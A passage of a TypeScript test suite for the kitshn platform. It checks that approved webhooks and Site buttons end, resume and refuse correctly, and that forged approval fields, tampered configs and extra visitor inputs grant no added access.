    expect(stored(f).inbound).toBeUndefined();
  });
  scenario("a deploy removes an approved and an ended webhook", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    await end(f, request, "webhook:ci");
    const { inbound: _gone, ...less } = active;
    expect(await release(f, less)).toMatchObject({ ok: true });
    expect(stored(f).inbound).toBeUndefined();
    await passed(f, () => set(f));
    expect(await release(f, less)).toMatchObject({ ok: true });
    expect(stored(f).inbound).toBeUndefined();
  });
  scenario("the owner takes the webhook over, then the same recipe goes out by bot", async (f) => {
    await ready(f);
    const only = { collections: { notes: {} }, inbound: { ci } };
    const request = await passed(f, () => set(f, only));
    await end(f, request, "webhook:ci");
    expect(await again(f, "webhook:ci", "owner")).toMatchObject({ ok: true });
    expect(await calls(f)).toBe(true);
    const done = await release(f, only);
    expect({ deployed: done.ok, works: await calls(f) }).not.toEqual({ deployed: true, works: false });
  });
  scenario("one approver is not asked for a webhook that is refused afterwards", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    putMember(f.sql, {
      kind: "leaf",
      id: "ann",
      verifier: "person",
      externalId: "ann@example.com",
      body: {},
    });
    f.grant("garden", "ann", { asks: "jo" });
    const only = { collections: { notes: {} }, inbound: { ci: { ...ci, maxBodyBytes: 9 } } };
    const asked = await set(f, only, "ann");
    if (!asked.askId) return expect(asked).toMatchObject({ ok: false, error: { code: "refused" } });
    const answer = {
      askId: asked.askId,
      answer: "approve",
      duration: "once",
      targetScope: "card",
      opScope: "op",
    };
    expect(await f.op("jo", "ask.answer", answer)).toMatchObject({ ok: true });
    expect(await set(f, only, "ann")).toMatchObject({ ok: true });
  });

  for (const [name, start] of Object.entries({
    "Ask again": (f: Fixture) => again(f, "hook:contact", "owner"),
    "a changed config": (f: Fixture) =>
      set(f, { ...active, hooks: { contact: { ...contact, maxAttempts: 7 }, mail } }, "owner"),
    "a deploy": (f: Fixture) =>
      release(f, { ...active, hooks: { contact: { ...contact, maxAttempts: 7 }, mail } }, "owner"),
  }))
    scenario(`what waited at End does not go out after ${name}`, async (f) => {
      await ready(f);
      const request = await passed(f, () => set(f));
      const { due, sent } = await waiting(f);
      await end(f, request, "hook:contact");
      f.advance(1000);
      expect(await start(f)).toMatchObject({ ok: true });
      expect((await send(f)).ok).toBe(true);
      await due();
      expect(sent).toEqual(["waits"]);
    });
  scenario("nobody sets or removes since, and later changes drop nothing", async (f) => {
    await ready(f);
    const own = { ...active, hooks: { contact: { ...contact, since: 9e15, approval: "x" }, mail } };
    expect(await set(f, own, "owner")).toMatchObject({ ok: true });
    expect(stored(f).hooks.contact).toEqual({ ...contact, grantedBy: "owner" });
    expect(await release(f, own, "owner")).toMatchObject({ ok: true });
    expect(stored(f).hooks.contact).not.toHaveProperty("since");
    await set(f, {}, "owner");
    const request = await passed(f, () => set(f));
    await end(f, request, "hook:contact");
    await again(f, "hook:contact", "owner");
    const { since } = stored(f).hooks.contact;
    expect(since).toEqual(expect.any(Number));
    f.advance(1000);
    const { due, sent } = await waiting(f);
    for (const given of [undefined, 0, 1, 9e15]) {
      const hook = { ...contact, maxAttempts: 7, ...(given === undefined ? {} : { since: given }) };
      expect(await set(f, { ...active, hooks: { contact: hook, mail } }, "owner")).toMatchObject({
        ok: true,
      });
      expect(stored(f).hooks.contact.since).toBe(since);
      expect(await release(f, { ...active, hooks: { contact: hook, mail } }, "owner")).toMatchObject({
        ok: true,
      });
      expect(stored(f).hooks.contact.since).toBe(since);
    }
    await due();
    expect(sent).toEqual(["waits", "waits"]);
  });
  scenario("since makes no kept hook look changed, and only map readers see it", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    await end(f, request, "hook:contact");
    await again(f, "hook:contact", "owner");
    const at = String(stored(f).hooks.contact.since);
    // bot takes it on approvals once, and the same config again asks for no hook.
    const next = await passed(f, () => set(f));
    const since = expect.any(Number);
    expect(stored(f).hooks.contact).toEqual({ ...contact, grantedBy: "bot", approval: next, since });
    expect(stored(f).hooks.contact.since).toBeGreaterThanOrEqual(Number(at));
    const same = await set(f);
    expect(await page(f, same.askId)).toContain("Changes nothing");
    await end(f, next, "hook:contact");
    await again(f, "hook:contact", "owner");
    f.shareWith("everyone", { level: "use" });
    expect(await send(f)).toHaveProperty("since");
    // On the map it stands beside `grantedBy`, for the same readers. No answer of the Site holds it (`site-router.ts`).
    const { cards } = readState(f.sql, loadGraph(f.sql), "everyone" as never, Date.now());
    // oxlint-disable-next-line typescript/no-explicit-any
    const seen = (cards.find(({ id }) => id === cardId) as any)?.capabilities.data?.config.hooks.contact;
    expect("since" in (seen ?? {})).toBe("grantedBy" in (seen ?? {}));
    expect(at).not.toBe("undefined");
  });

  scenario("a new call waits through the error, goes out once, and never after End", async (f) => {
    await ready(f);
    const checked = {
      target: mail.target,
      delivery: "queue",
      turnstile: { secretStore: { storeId: "vault", key: "OTHER" } },
    };
    const request = await passed(f, () => set(f, { ...active, hooks: { contact, checked, mail } }));
    let spy = broken();
    const held = (await send(f)) as { held?: object };
    expect(held.held).toEqual({ targetCard: null, targetPlace: null, turnstileSecret: null });
    expect(await send(f, "mail")).toMatchObject({ held: { targetCard: "mailer" } });
    expect(await f.site().resolveHook(cardId, "checked", true)).not.toHaveProperty("held");
    expect(JSON.stringify(held)).not.toContain("secret-part");
    const { call, due, row, sent } = queue(f);
    const { id } = await call("new");
    await due();
    expect(await row(id)).toMatchObject({ status: "queued", attempts: 0 });
    spy.mockRestore();
    await due();
    await due();
    expect(sent).toEqual(["new"]);
    spy = broken();
    const other = await call("second");
    await due();
    await end(f, request, "hook:contact");
    spy.mockRestore();
    f.advance(1000);
    await passed(f, () => again(f, "hook:contact"));
    await due();
    expect([sent, (await row(other.id))!.status]).toEqual([["new"], "failed"]);
  });

  scenario("the page names the reader of an answer for each sync hook and no other", async (f) => {
    await ready(f);
    const crons = { daily: { hook: "timed", schedule: "0 6 * * *" } };
    const hooks = {
      plain: mail,
      out: { target: ext("URL"), delivery: "sync" },
      raw: { ...mail, envelope: "raw" },
      boss: { ...mail, level: "control" },
      timed: mail,
      late: { ...mail, delivery: "queue" },
      contact,
    };
    const request = await passed(f, () => set(f, { ...active, hooks, crons }));
    const asked = await set(f, {
      ...active,
      hooks: {
        ...hooks,
        late: mail,
        contact: { ...contact, delivery: "sync" },
        plain: { ...mail, delivery: "queue" },
      },
      crons,
    });
    const changed = await page(f, asked.askId);
    expect(changed).toContain("Hook late · Whoever sends it reads the answer of mailer.");
    expect(changed).toContain("Hook contact · Whoever sends it reads the answer of that address.");
    expect(changed).not.toContain("Hook plain · Whoever sends it");
    await end(f, request, "hook:out");
    const once = await page(f, (await again(f, "hook:out")).askId);
    expect(once).toContain("Hook out · Whoever sends it reads the answer of that address.");
    expect(once).not.toContain("secret-part");
  });
  scenario("the first lines name each hook, and who reads its answer", async (f) => {
    await ready(f);
    const crons = { daily: { hook: "timed", schedule: "0 6 * * *" } };
    const late = { ...mail, delivery: "queue" };
    const asked = await set(f, {
      hooks: { plain: mail, boss: { ...mail, level: "control" }, timed: mail, late },
      crons,
    });
    const said = (await page(f, asked.askId))
      .split("\n")
      .filter((text) => /reads the answer|can send data/.test(text));
    const sends = "can send data to mailer, with their name and groups";
    const reads = "Whoever sends it reads the answer of mailer.";
    expect(said).toEqual([
      `Hook plain · Whoever may use the app ${sends}.`,
      `Hook plain · ${reads}`,
      `Hook boss · Whoever controls the app ${sends}.`,
      `Hook boss · ${reads}`,
      `Hook timed · Whoever may use the app ${sends}. kitshn also sends some at set times.`,
      `Hook timed · ${reads}`,
      `Hook late · Whoever may use the app ${sends}.`,
    ]);
  });
});

describe("the buttons of a Site on the approvals of several people", () => {
  const cardId = "site";
  const kv = { cardId: "panel", op: "site.kv_set", fixedInput: { key: "lamp" }, allowInputKeys: ["value"] };
  // Detached, so that kitshn checks the button before it looks for the machine.
  const act = { cardId: "app", op: "action.restart", fixedInput: { detach: true } };
  const active = { ops: { lamp: kv, restart: act } };
  const ready = async (f: Fixture) => {
    const capabilities = { workload: { driver: "site" }, data: { kv: true } } as never;
    putCard(f.sql, card("panel", { roomId: "garden", capabilities }));
    const restart = { title: "Restart", level: "use", run: ["restart"], grantedBy: "owner" };
    const workload = { driver: "compose", hostname: "app.example.com" };
    const all = { workload, actions: { restart } } as never;
    putCard(f.sql, card("app", { roomId: "garden", placeId: "box", capabilities: all }));
    f.changed();
  };
  const set = (f: Fixture, config: object = active) =>
    f.op("bot", "site.configure", { cardId, active: config });
  const passed = async (f: Fixture, send: () => Promise<Answer>) => {
    const asked = await send();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await send();
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return asked.askId!;
  };
  const press = (f: Fixture, who = "jo", given: object = { value: "on" }, button = "lamp") =>
    f.site().siteOp(cardId, button, { leafId: who as MemberId, passkey: false }, given as never);
  const OVER = {
    status: "error",
    code: "refused",
    message: "This button does not work any more. Ask somebody who runs this app.",
  };

  scenario("people approve a button once, and each press needs the right of who presses", async (f) => {
    await ready(f);
    const asked = await set(f);
    const page = (await f.view("jo", asked.askId!))!.effects.join("\n");
    expect(page).toContain("Button lamp · Only for somebody who may do that without the button too.");
    expect(page).toContain(
      'Button lamp · Signed-in visitors with that right can change the data of panel, and choose "value".',
    );
    expect(page).toContain("Always sends: key: lamp");
    expect(page).toContain(
      "Button restart · Signed-in visitors with that right can run the Action restart of app.",
    );
    expect(page).toContain("Whoever deploys the app can also press both for such a visitor.");
    expect(page).toContain("Whoever controls app can change what the Action restart does.");
    expect(page).not.toContain("when a call comes");
    await both(f, asked.askId);
    expect(await set(f)).toMatchObject({ ok: true });
    expect(await press(f)).toMatchObject({ status: "ok" });
    expect(await press(f, "owner")).toMatchObject({ status: "ok" });
    // The Action got as far as its machine, which is not there.
    const started = await press(f, "jo", {}, "restart");
    expect(started).toMatchObject({ status: "error", code: expect.not.stringMatching("refused") });
    // Somebody without the right, somebody whose own share asks for approvals, and a visitor.
    for (const who of ["kim", "bot", "everyone"])
      expect(await press(f, who), who).toMatchObject({ status: "error" });
    expect(f.requests()).toHaveLength(1);
  });

  scenario("it ends by itself, with a lost share, and an error ends nothing", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    const end = { cardId, request, action: "button:lamp" };
    expect(await f.op("owner", "card.look_end", end)).toMatchObject({ ok: true });
    expect(await press(f)).toMatchObject(OVER);
    const views = async () => (await f.op("owner", "site.approvals", { cardId })).data.approvals;
    expect(await views()).toMatchObject([
      { name: "button:lamp", approval: { ended: { why: "end" } } },
      { name: "button:restart", approval: { ended: null } },
    ]);
    await passed(f, () => f.op("bot", "site.configure", { cardId, again: "button:lamp" }));
    expect(await press(f)).toMatchObject({ status: "ok" });
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    const broken = vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      const holds = () => {
        throw new Error("Exceeded allowed rows read");
      };
      return requests && { ...requests, holds };
    });
    expect(await press(f)).toMatchObject({ status: "error", code: "offline" });
    broken.mockRestore();
    expect(await press(f)).toMatchObject({ status: "ok" });
    f.unshare();
    expect(await press(f)).toMatchObject(OVER);
  });

  scenario("the approvals give the named operation on its card and nothing else", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    const stored = () => loadGraph(f.sql).cards.get(cardId as never)!.capabilities.data!;
    const tamper = (button: object) =>
      f.sql.exec(
        "UPDATE card_capabilities SET config=json_set(config,'$.ops.lamp',json(?)) WHERE card_id=? AND capability='data'",
        JSON.stringify({ ...(stored().config as any).ops.lamp, ...button }),
        cardId,
      );
    for (const other of [{ op: "site.kv_delete" }, { cardId: "site" }]) {
      tamper(other);
      expect((await press(f)).status, JSON.stringify(other)).toBe("error");
      tamper(kv);
      expect(await press(f)).toMatchObject({ status: "ok" });
    }
  });

  scenario("nobody approves a button that works on more than its card", async (f) => {
    await ready(f);
    const key = { cardId: "app", op: "exec.run", fixedInput: { argv: ["ls"], secrets: ["app"] } };
    const asked = await set(f, { ops: { key } });
    expect((await f.view("jo", asked.askId!))!.effects.join()).not.toContain("works on your approvals");
    await both(f, asked.askId);
    expect(await set(f, { ops: { key } })).toMatchObject({ ok: true });
    expect((await f.op("owner", "site.approvals", { cardId })).data).toEqual({ approvals: [] });
    // As before there were approvals for buttons.
    expect(await press(f, "jo", {}, "key")).toMatchObject({ status: "error" });
  });

  scenario("a button of somebody who holds it alone rests on no approvals", async (f) => {
    await ready(f);
    expect(await f.op("owner", "site.configure", { cardId, active })).toMatchObject({ ok: true });
    expect((await f.op("owner", "site.approvals", { cardId })).data).toEqual({ approvals: [] });
    expect(await press(f)).toMatchObject({ status: "ok" });
  });

  scenario("the page shows the fixed values, which whoever sees the card reads already", async (f) => {
    await ready(f);
    const lamp = { ...kv, fixedInput: { key: "lamp", colors: ["red", ""] } };
    const asked = await set(f, { ops: { lamp } });
    const page = (await f.view("jo", asked.askId!))!.effects.join("\n");
    expect(page).toContain("Button lamp · Always sends: key: lamp, colors.0: red, colors.1: empty");
    expect(page).not.toContain("Works only while bot");
    await both(f, asked.askId);
    expect(await set(f, { ops: { lamp } })).toMatchObject({ ok: true });
    f.shareWith("kim", { level: "view" });
    f.changed();
    expect(JSON.stringify(await f.own("kim", "state.read", {}))).toContain('"colors":["red",""]');
  });

  scenario("a button on approvals never stops in silence", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    f.shareWith("kim", { level: "control" });
    f.grant("panel", "kim", { targetKind: "card", level: "use", ops: ["site.kv_get"] });
    f.grant("app", "kim", { targetKind: "card", level: "view" });
    f.changed();
    const next = { ops: { ...active.ops, lamp: { ...kv, fixedInput: { key: "door" } } } };
    for (const send of [
      () => f.op("kim", "site.configure", { cardId, active: next }),
      () => f.op("kim", "site.configure", { cardId, again: "button:lamp" }),
    ])
      expect((await send()).data?.changeId ?? "0").toBe("0");
    const manifest = await manifestOf(FILES, { hostnames: [], active: next as never });
    const deploy = await f.op("bot", "release.deploy", { cardId, manifest });
    expect(deploy, JSON.stringify(deploy)).toMatchObject(asks);
    expect(await press(f)).toMatchObject({ status: "ok" });
    expect((await f.op("owner", "site.approvals", { cardId })).data.approvals[0].approval).toMatchObject({
      request,
      ended: null,
    });
  });
});

describe("what the buttons of a Site keep to", () => {
  const cardId = "site";
  const kv = { cardId: "panel", op: "site.kv_set", fixedInput: { key: "lamp" }, allowInputKeys: ["value"] };
  const act = { cardId: "app", op: "action.restart", fixedInput: { detach: true } };
  const active = { ops: { lamp: kv, restart: act } };
  const actions = (f: Fixture, more: object) => {
    const restart = { title: "Restart", level: "use", run: ["restart"], grantedBy: "owner" };
    const workload = { driver: "compose", hostname: "app.example.com" };
    const all = { workload, actions: { restart: { ...restart, ...more } } } as never;
    putCard(f.sql, card("app", { roomId: "garden", placeId: "box", capabilities: all }));
    f.changed();
  };
  const ready = async (f: Fixture) => {
    const capabilities = { workload: { driver: "site" }, data: { kv: true } } as never;
    putCard(f.sql, card("panel", { roomId: "garden", capabilities }));
    putCard(f.sql, card("vault", { roomId: "garden" }));
    actions(f, {});
  };
  const set = (f: Fixture, config: object = active, who = "bot") =>
    f.op(who, "site.configure", { cardId, active: config });
  const again = (f: Fixture, name: string, who = "bot") =>
    f.op(who, "site.configure", { cardId, again: name });
  const passed = async (f: Fixture, send: () => Promise<Answer>) => {
    const asked = await send();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await send();
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return asked.askId!;
  };
  const press = (f: Fixture, who = "jo", given: object = { value: "on" }, button = "lamp") =>
    // oxlint-disable-next-line typescript/no-explicit-any
    f
      .site()
      .siteOp(cardId, button, { leafId: who as MemberId, passkey: false }, given as never) as Promise<any>;
  const page = async (f: Fixture, id: string | undefined) => (await f.view("jo", id!))!.effects.join("\n");
  // oxlint-disable-next-line typescript/no-explicit-any
  const stored = (f: Fixture): any => loadGraph(f.sql).cards.get(cardId as never)!.capabilities.data!.config;
  const views = async (f: Fixture) =>
    Object.fromEntries(
      // oxlint-disable-next-line typescript/no-explicit-any
      (await f.op("owner", "site.approvals", { cardId })).data.approvals.map((each: any) => [
        each.name,
        each.approval.ended,
      ]),
    );
  const OVER = "This button does not work any more. Ask somebody who runs this app.";
  const plainDeploy = async (f: Fixture, config: object, who: string) =>
    f.op(who, "release.deploy", {
      cardId,
      manifest: await manifestOf(FILES, { hostnames: [], active: config as never }),
    });

  for (const [where, storeId] of [
    ["another card", "vault"],
    ["its own card", "app"],
  ] as const)
    scenario(`an Action that reads the keys of ${where}: approved means it works`, async (f) => {
      await ready(f);
      actions(f, { secrets: [storeId] });
      const only = { ops: { restart: act } };
      const asked = await set(f, only);
      const text = asked.askId ? await page(f, asked.askId) : "";
      expect(text.includes("Button restart · Signed-in"), text).toBe(storeId === "app");
      if (storeId !== "app") return;
      await both(f, asked.askId);
      expect(await set(f, only)).toMatchObject({ ok: true });
      const answer = await press(f, "owner", {}, "restart");
      expect(answer.message).not.toMatch(/does not work any more|reaches only the card/);
    });
  scenario("the page names the keys that the Action of a button reads", async (f) => {
    await ready(f);
    for (const key of ["B_KEY", "A_KEY"])
      await f.op("owner", "values.set", { cardId: "app", key, value: `v-${key}`, preview: false });
    const lines = async () => page(f, (await set(f, { ops: { restart: act } })).askId);
    const all = "The Action restart gets every key of app, also new ones. Now: ";
    expect(await lines()).not.toContain(all);
    actions(f, { secrets: ["app"] });
    const text = await lines();
    expect(text).toContain(`${all}A_KEY, B_KEY`);
    expect(text).not.toContain("v-A_KEY");
    const http = { run: undefined, kind: "http", method: "POST", url: "https://x.example.org/" };
    actions(f, { ...http, body: "{secret:A_KEY}" });
    expect(await lines()).toContain("The Action restart sends the keys A_KEY, with what they hold then.");
  });
  scenario("keys that an Action gets later end the button, or it goes on", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    actions(f, { secrets: ["app"] });
    const answer = await press(f, "owner", {}, "restart");
    const ended = (await views(f))["button:restart"];
    expect(answer.message === OVER).toBe(ended !== null);
  });
  scenario("a command with the keys of a card, and an operation that also needs the machine", async (f) => {
    await ready(f);
    putCard(
      f.sql,
      card("svc", {
        roomId: "garden",
        placeId: "box",
        capabilities: { workload: { driver: "service" } } as never,
      }),
    );
    f.changed();
    const run = {
      cardId: "app",
      op: "exec.run",
      fixedInput: { argv: ["ls"], secrets: ["vault"], detach: true },
    };
    const asksFor: string[] = [];
    for (const [name, button] of Object.entries({
      run,
      apply: { cardId: "svc", op: "service.apply" },
      entries: { cardId, op: "site.approvals" },
      jobs: { cardId: "app", op: "jobs.list" },
      state: { cardId: "app", op: "state.read" },
      confirm: { cardId: "app", op: "routes.configure" },
      upload: { cardId: "app", op: "cf-app.assets_upload" },
    })) {
      const asked = await set(f, { ops: { [name]: button } });
      if (!(await page(f, asked.askId)).includes(`Button ${name} · Signed-in`)) continue;
      asksFor.push(name);
      await both(f, asked.askId);
      expect(await set(f, { ops: { [name]: button } })).toMatchObject({ ok: true });
      expect(await press(f, "owner", {}, name)).toMatchObject({ status: "ok" });
    }
    // The others need more than their card, or kitshn asks nobody about them.
    expect(asksFor).toEqual(["entries"]);
  });

  scenario("nobody gets more by a button", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    f.shareWith("kim", { level: "control" });
    f.shareWith("everyone", { level: "use" });
    f.changed();
    for (const who of ["kim", "bot", "everyone", "shop"])
      expect((await press(f, who)).status, who).toBe("error");
    expect((await press(f, "kim", {}, "restart")).status).toBe("error");
    f.grant("panel", "kim", { targetKind: "card", level: "use" });
    f.changed();
    expect((await press(f, "kim")).status).toBe("ok");
    // What the visitor adds changes neither the card nor the key.
    for (const more of [{ cardId: "site" }, { key: "door" }, { action: "x" }, { __proto__: 1 }])
      expect((await press(f, "kim", { value: "on", ...more })).status).toBe("ok");
    const read = async (key: string) => f.op("owner", "site.kv_get", { cardId: "panel", key });
    expect((await read("door")).data?.value ?? null).toBeNull();
    f.sql.exec("DELETE FROM wires WHERE id='panel-kim'");
    expect((await press(f, "kim")).status).toBe("error");
    // The token of an agent with a share of its own.
    expect(f.requests()).toHaveLength(1);
  });
  scenario("a visitor whose share asks one person, or needs a passkey", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    f.grant("panel", "kim", { targetKind: "card", level: "use", needsPasskey: true });
    f.changed();
    expect(await press(f, "kim")).toMatchObject({ status: "error", code: "passkey" });
    f.grant("panel", "kim", { targetKind: "card", level: "use", asks: "jo" });
    f.changed();
    const asked = await press(f, "kim");
    expect(asked).toMatchObject({ status: "ask" });
    const request = stored(f).ops.lamp.approval;
    await f.op("owner", "card.look_end", { cardId, request, action: "button:lamp" });
    const answer = {
      askId: asked.askId,
      answer: "approve",
      duration: "once",
      targetScope: "card",
      opScope: "op",
    };
    expect(await f.op("jo", "ask.answer", answer)).toMatchObject({ ok: true });
    expect(await press(f, "kim")).toMatchObject({ status: "error", message: OVER });
  });
  for (const by of ["bot", "owner"])
    scenario(`End while the visitor waits for an approval to run the Action, set up by ${by}`, async (f) => {
      await ready(f);
      f.awake.add("box");
      if (by === "bot") await passed(f, () => set(f));
      else expect(await set(f, active, "owner")).toMatchObject({ ok: true });
      f.grant("app", "kim", { targetKind: "card", level: "use", asks: "jo" });
      f.changed();
      const asked = await press(f, "kim", {}, "restart");
      expect(asked, JSON.stringify(asked)).toMatchObject({ status: "ask" });
      if (by === "bot") {
        const request = stored(f).ops.restart.approval;
        await f.op("owner", "card.look_end", { cardId, request, action: "button:restart" });
      } else expect(await set(f, {}, "owner")).toMatchObject({ ok: true });
      const answer = {
        askId: asked.askId,
        answer: "approve",
        duration: "once",
        targetScope: "card",
        opScope: "op",
      };
      // The visitor has their own right, and jo says yes to exactly this run.
      expect(await f.op("jo", "ask.answer", answer)).toMatchObject({ ok: true });
      expect(f.sql.exec("SELECT id FROM jobs").toArray()).toHaveLength(1);
    });

  scenario("a Pause ends it for good", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    f.pause(true);
    f.changed();
    expect((await press(f)).status).toBe("error");
    f.pause(false);
    f.changed();
    expect(await press(f)).toMatchObject({ message: OVER });
    expect(await views(f)).toMatchObject({ "button:lamp": { why: "pause" } });
  });
  const lost: Record<string, (f: Fixture) => unknown> = {
    "the card moves where the share does not reach": (f) =>
      f.op("owner", "card.move", { cardId: "panel", toRoomId: "shed" }),
    "jo loses the Room": (f) => f.sql.exec("DELETE FROM wires WHERE id='jo'"),
    "the share of bot goes": (f) => f.unshare(),
    "the feature goes off": (f) => void (f.flags.enabled = false),
    "the card goes": (f) => f.op("owner", "card.delete", { cardId: "panel" }),
  };
  for (const [what, happens] of Object.entries(lost))
    scenario(`no press after ${what}`, async (f) => {
      await ready(f);
      await passed(f, () => set(f));
      expect((await press(f, "owner")).status).toBe("ok");
      await happens(f);
      const answer = await press(f, "owner");
      expect(answer.status).toBe("error");
    });
  scenario("swap, rename, each input: which ones ask", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    const { ops } = active;
    const changes: Record<string, object> = {
      swap: { lamp: act, restart: kv },
      rename: { other: kv, restart: act },
      op: { ...ops, lamp: { ...kv, op: "site.kv_patch" } },
      card: { ...ops, lamp: { ...kv, cardId: "site" } },
      fixed: { ...ops, lamp: { ...kv, fixedInput: { key: "door" } } },
      moreFixed: { ...ops, lamp: { ...kv, fixedInput: { key: "lamp", ifVersion: 1 } } },
      allow: { ...ops, lamp: { ...kv, allowInputKeys: ["value", "ifVersion"] } },
      level: { ...ops, lamp: { ...kv, level: "control" } },
      static: {
        ...ops,
        restart: { ...act, op: "action.run", fixedInput: { action: "restart", detach: true } },
      },
    };
    for (const [name, next] of Object.entries(changes)) {
      const asked = await set(f, { ops: next });
      expect(asked, name + JSON.stringify(asked)).toMatchObject(asks);
      expect(await page(f, asked.askId), name).toMatch(
        /Button \S+ · (Signed-in visitors with that right|Whoever controls the app and is signed in) can /,
      );
    }
    // The order of the keys, and forged fields, change nothing.
    const forged = {
      lamp: { ...kv, approval: "x", grantedBy: "owner" },
      restart: { fixedInput: act.fixedInput, op: act.op, cardId: act.cardId },
    };
    expect(await set(f, { ops: forged }, "owner")).toMatchObject({ ok: true });
    expect(stored(f).ops.lamp).toMatchObject({ approval: request, grantedBy: "bot" });
  });
  scenario("no other way writes a request into a button", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    const forged = {
      ops: { lamp: { ...kv, fixedInput: { key: "door" }, approval: request, grantedBy: "bot" } },
    };
    const workload = { version: 1, grantedBy: null, config: { driver: "site" } };
    const data = { version: 1, grantedBy: null, config: forged };
    const made = {
      cardId: "copy",
      title: "Copy",
      roomId: "garden",
      placeId: null,
      capabilities: { workload, data },
    };
    for (const [name, input] of [
      ["card.create", made],
      ["card.set_capability", { cardId, capability: "data", config: forged }],
    ] as const)
      expect((await f.op("owner", name, input)).ok, name).toBe(false);
    // An owner who sends it: their own access, no request.
    const { changeId } = (await set(f, forged, "owner")).data;
    expect(stored(f).ops.lamp).toEqual({ ...kv, fixedInput: { key: "door" }, grantedBy: "owner" });
    expect(await f.op("owner", "change.undo", { changeId })).toMatchObject({ ok: false });
    // kim holds the Site alone, not the panel.
    f.shareWith("kim", { level: "control" });
    f.grant("panel", "kim", { targetKind: "card", level: "use", ops: ["site.kv_get", "site.configure"] });
    f.changed();
    await set(f, {}, "owner");
    await set(f, forged, "kim");
    expect(stored(f).ops?.lamp ?? {}).not.toHaveProperty("approval");
    expect((await press(f)).status).toBe("error");
  });
  scenario("a deploy of the same recipe keeps it, removes it, and rolls back without it", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    const release = async (config: object) => {
      let started = await plainDeploy(f, config, "bot");
      if (started.askId) {
        await both(f, started.askId);
        started = await plainDeploy(f, config, "bot");
      }
      expect(started, JSON.stringify(started)).toMatchObject({ ok: true });
      const { revision } = started.data;
      await f.upload(revision, FILES);
      const manifest = await manifestOf(FILES, { hostnames: [], active: config as never });
      expect(await f.op("bot", "release.activate", { cardId, revision, manifest })).toMatchObject({
        ok: true,
      });
    };
    await release({ ops: { ...active.ops, lamp: { ...kv, approval: "x", grantedBy: "owner" } } });
    expect(stored(f).ops.lamp.approval).toBe(request);
    expect((await press(f)).status).toBe("ok");
    await release({ ops: { restart: act } });
    expect((await press(f)).status).toBe("error");
    expect(stored(f).ops.restart.approval).toBe(request);
  });

  scenario("the page shows fixed values that cannot pose as others, whole", async (f) => {
    await ready(f);
    const tricky = {
      ...kv,
      fixedInput: {
        key: "door",
        note: "x, key: lamp",
        long: "a".repeat(3000),
        on: true,
        text: "true",
        none: null,
      },
    };
    const asked = await set(f, { ops: { lamp: tricky, two: { ...act, allowInputKeys: ["params", "cwd"] } } });
    expect(await page(f, asked.askId)).toContain("a".repeat(3000));
  });
  scenario("who sees, ends and starts again", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    f.shareWith("kim", { level: "view" });
    f.shareWith("everyone", { level: "view" });
    f.changed();
    const { data } = await f.op("kim", "site.approvals", { cardId });
    expect(data.approvals).toHaveLength(2);
    for (const { approval: each } of data.approvals) expect(each).toMatchObject({ by: [], people: 2 });
    expect(JSON.stringify(data)).not.toMatch(/owner|jo\b/);
    expect(await f.as({ memberId: "everyone" }, "site.approvals", { cardId })).toMatchObject({ ok: false });
    const end = { cardId, request, action: "button:lamp" };
    expect((await f.op("kim", "card.look_end", end)).ok).toBe(false);
    expect((await press(f)).status).toBe("ok");
    expect(await f.op("jo", "card.look_end", end)).toMatchObject({ ok: true });
    expect(await press(f)).toMatchObject({ message: OVER });
    expect((await press(f, "owner", {}, "restart")).message).not.toBe(OVER);
    // Somebody who runs the Site alone and not the panel cannot start it, and it stays on its approvals.
    f.shareWith("kim", { level: "control" });
    f.changed();
    const refused = await again(f, "button:lamp", "kim");
    expect(refused.ok).toBe(false);
    expect(await again(f, "button:lamp", "owner")).toMatchObject({ ok: true });
    expect(stored(f).ops.lamp).toEqual({ ...kv, grantedBy: "owner" });
    expect((await press(f)).status).toBe("ok");
  });
  scenario("what an ordinary change by somebody without the right does to an approved button", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    f.shareWith("kim", { level: "control" });
    f.grant("panel", "kim", { targetKind: "card", level: "use", ops: ["site.configure"] });
    f.grant("app", "kim", { targetKind: "card", level: "use", ops: ["site.configure"] });
    f.changed();
    expect(await set(f, { ...active, kv: true }, "kim")).toMatchObject({ ok: true });
    expect((await press(f)).status).toBe("ok");
    // The operation becomes one that nobody can approve.
    const next = { ops: { ...active.ops, lamp: { cardId: "panel", op: "github.dispatch" } } };
    expect(await set(f, next, "kim")).toMatchObject({ ok: false });
    // Whoever controls the Site may take a button out, and so may point it at nothing.
    expect(
      await set(f, { ops: { ...active.ops, restart: { ...act, op: "action.gone" } } }, "kim"),
    ).toMatchObject({ ok: true });
  });
  scenario("the recoverable press: an error, then again", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    const config = () => {
      const { ...own } = stored(f).ops.lamp;
      return JSON.stringify(own, Object.keys(own).toSorted());
    };
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    const spy = vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      const holds = () => {
        throw new Error("Exceeded allowed rows read");
      };
      return requests && { ...requests, holds };
    });
    f.changed();
    expect(await press(f)).toMatchObject({ code: "offline" });
    spy.mockRestore();
    f.changed();
    expect((await press(f)).status).toBe("ok");
    expect(await views(f)).toMatchObject({ "button:lamp": null });
    expect(config()).toContain("approval");
  });
